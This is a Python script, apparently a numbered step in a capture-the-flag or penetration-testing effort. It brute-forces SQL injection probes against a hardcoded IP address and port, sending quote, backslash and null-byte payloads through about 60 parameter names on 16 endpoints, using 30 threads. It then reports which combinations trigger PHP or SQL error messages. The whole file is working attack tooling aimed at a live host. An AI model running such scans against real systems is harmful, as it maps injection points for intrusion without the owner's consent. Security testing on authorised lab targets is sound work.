# -*- coding: utf-8 -*-
"""t89: 全站参数级 SQL 报错猎捕 —— 每个 endpoint × 每个参数名 × 注入载荷，检测 Fatal error/SQLSTATE"""
import itertools, time, hashlib, sys
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests

BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "Connection": "close"})

ENDPOINTS = [
    "/", "/search", "/archive", "/stats", "/export", "/feed", "/tools/hash",
    "/contact", "/sitemap.xml", "/healthz",
    "/lp-json/lp/v2/posts", "/lp-json/lp/v2/tags", "/lp-json/lp/v2/search",
    "/lp-json/lp/v2/byids", "/lp-json/lp/v2/archive", "/lp-json/lp/v2/ping",
]
PARAMS = ["q", "s", "id", "p", "page", "tag", "year", "month", "ids", "omit", "per_page",
          "sort", "order", "by", "dir", "col", "field", "table", "type", "format", "limit",
          "offset", "start", "count", "author", "cat", "category", "slug", "title", "keyword",
          "kw", "search", "filter", "where", "name", "user", "email", "msg", "message",
          "body", "content", "pid", "post", "comment", "c", "ar", "ex", "select", "from",
          "view", "mode", "op", "action", "algo", "tz", "lang", "q2", "s2", "kw2"]
PAYLOADS = ["'", "1'", "a'", "1)", "'||1||'", "\\", "`", "1%00", "0x27"]

ERRMARK = ["SQLSTATE", "Fatal error", "PDOException", "Warning:", "Uncaught", "syntax error",
           "unrecognized token", "no such", "General error"]

def probe(job):
    ep, pn, pl = job
    sep = "&" if "?" in ep else "?"
    url = BASE + ep + sep + pn + "=" + requests.utils.quote(pl, safe="")
    for attempt in range(2):
        try:
            r = requests.get(url, headers={"User-Agent": "Mozilla/5.0", "Connection": "close"}, timeout=15)
            hit = [m for m in ERRMARK if m in r.text]
            return (ep, pn, pl, r.status_code, len(r.content), hit, r.text[:0])
        except Exception as e:
            if attempt == 1:
                return (ep, pn, pl, -1, 0, ["CONN:" + type(e).__name__], "")
            time.sleep(0.3)

jobs = list(itertools.product(ENDPOINTS, PARAMS, PAYLOADS))
print("jobs:", len(jobs))
found = []
t0 = time.time()
with ThreadPoolExecutor(max_workers=30) as ex:
    futs = [ex.submit(probe, j) for j in jobs]
    done = 0
    for fu in as_completed(futs):
        done += 1
        ep, pn, pl, st, ln, hit, _ = fu.result()
        if hit and not any(h.startswith("CONN:") for h in hit):
            found.append((ep, pn, pl, st, ln, hit))
        if done % 1500 == 0:
            print("  %d/%d %.0fs found=%d" % (done, len(jobs), time.time()-t0, len(found)))

print("\n=== 命中（有 PHP/SQL 报错）%d ===" % len(found))
bykey = {}
for ep, pn, pl, st, ln, hit in found:
    bykey.setdefault((ep, pn), []).append((pl, st, ln, tuple(hit)))
for (ep, pn), lst in sorted(bykey.items()):
    print("  %-32s %-12s" % (ep, pn))
    for pl, st, ln, hit in lst:
        print("       payload=%-10r st=%-4d len=%-6d %s" % (pl, st, ln, ",".join(hit)))

print("\n=== 无报错参数（对照组）===")
notfound = set((ep, pn) for ep, pn, pl, st, ln, hit in [] )
print("  elapsed %.1fs" % (time.time()-t0))
